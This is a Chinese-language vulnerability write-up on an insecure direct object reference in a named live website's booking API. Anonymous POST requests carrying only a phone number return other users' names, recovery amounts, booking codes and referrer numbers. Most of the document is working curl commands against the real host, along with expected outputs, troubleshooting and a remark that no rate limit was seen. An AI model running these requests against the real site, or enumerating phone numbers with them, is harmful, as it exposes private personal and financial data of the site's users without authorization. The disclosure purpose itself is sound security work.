# 预约查询接口 IDOR：仅凭手机号匿名读取他人姓名 / 恢复金额 / 预约码 / 推荐人

## 1. 前置

- **零账号、零 Cookie、零登录态**。
- 一个 11 位手机号（接口只校验格式，不做归属校验）。
- `Content-Type: application/x-www-form-urlencoded`；`-k` 跳过证书告警。

## 2. 接口族

| action | 作用 | 是否鉴权 |
|---|---|---|
| `apply` | 创建预约/回收登记 | 否（匿名可写） |
| `query` | 按手机号查询登记详情 | **否（本条缺陷）** |
| `shipping` | 按手机号查询邮寄进度 | **否（同族缺陷）** |

基础形态：`POST /api/info.php?action=<action>`，body 为 form-urlencoded。

## 3. 步骤

### 3.1 先自建一条对照记录（保证读取的是一条真实库内记录）

```bash
B='https://hw.huabanqb.com'; CT='Content-Type: application/x-www-form-urlencoded'
DEV='dev_a_1700000000'

curl -sk -X POST "$B/api/info.php?action=apply" -H "$CT" -H "Device-Id: $DEV" \
  --data-urlencode "device_id=$DEV" \
  --data-urlencode 'contact=<11位手机号>' \
  --data-urlencode 'name=<姓名>' \
  --data-urlencode 'idcard=011234' \
  --data-urlencode 'recovery_amount=1234.56' \
  --data-urlencode 'referrer=<11位手机号>'
```

回显形态：

```json
{"code": 1, "msg": "预约成功",
 "data": {"name": "<姓名>", "contact": "<11位手机号>", "recovery_amount": "1234.56",
          "invite_code": "<8位专属预约码>", "referrer_phone": null,
          "createtime": "<YYYY-MM-DD HH:MM:SS>"}}
```

### 3.2 ★核心：换一个完全无关的 Device-Id 读取同一条记录

```bash
curl -sk -X POST "$B/api/info.php?action=query" -H "$CT" \
  -H 'Device-Id: dev_completely_different' \
  -d 'device_id=dev_completely_different&contact=<同一手机号>'
```

回显：`code:1`，`data` 与 3.1 完全一致（`invite_code` 逐字符相同）。

**判据**：服务端未做「调用方 ↔ 记录归属」校验，IDOR 成立。

### 3.3 连 Device-Id 都省掉（证明零鉴权，而非跨设备绑定缺陷）

```bash
curl -sk -X POST "$B/api/info.php?action=query" -d 'contact=<同一手机号>'
```

仍是 `code:1` + 全字段 ⇒ 没有任何设备/会话维度参与鉴权。

### 3.4 同族分支 `action=shipping`

```bash
curl -sk -X POST "$B/api/info.php?action=shipping" -H "$CT" \
  -H 'Device-Id: dev_completely_different' \
  -d 'device_id=dev_completely_different&contact=<同一手机号>'
#  → {"code":1,"msg":"查询成功","data":{"shipping_status":"等待审核"}}
```

同一缺陷模式，说明是接口族整体缺归属校验，不是单点。

## 4. 证伪条件（必做）

若对非创建者会话（或零 Device-Id）返回 `{"code":0,...}`、或要求登录态/短信验证码，则本条不成立。

实测三种独立会话（自建 Device-Id、完全不同 Device-Id、零 Device-Id）全部返回全字段成功 ⇒ 结论成立。

**假阳性排除**：不要只用同一 Cookie/同一 Device-Id 复读（那只证明能读自己）；必须用**另一个独立会话**并核对 `invite_code` 等字段与自己创建时一致。

## 5. 影响与边界（如实标注）

- **已实证**：任意匿名请求凭一个手机号即可读取该号登记记录的姓名、恢复/回收金额、专属预约码、推荐人手机号、预约时间与邮寄进度。
- **可枚举性**：接口只要求手机号格式合法，本测试未观察到明显频率限制，但**未做批量枚举验证**；实际批量读取真实用户需额外的号码来源。
- **未取得**：后台权限、数据库权限、资金操作；本条是只读数据面越权。
- **验证边界**：所有读取均基于自己用 `action=apply` 创建的测试记录；未对无关真实用户的号码做批量查询。

## 6. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| `{"code":0,...}` | 该手机号无登记记录；先 `action=apply` 建一条 |
| 400 / 空响应 | 未用 form-urlencoded，或 `contact` 不是 11 位数字 |
| 返回的记录与预期不符 | 目标站有多个 action 表，`query` 与 `shipping` 数据源不同，分别验 |
| 想验证「是否只读自己」 | 必须换独立会话 + 不同 Device-Id，并比对 `invite_code` |
| TLS 报错 | 加 `-k` |

## 7. 检索词

huabanqb、info.php、action=query、action=shipping、action=apply、Device-Id、device_id、手机号查询、预约查询、恢复金额、recovery_amount、invite_code、推荐人、referrer_phone、createtime、邮寄进度、shipping_status、IDOR、未授权、零鉴权、PHP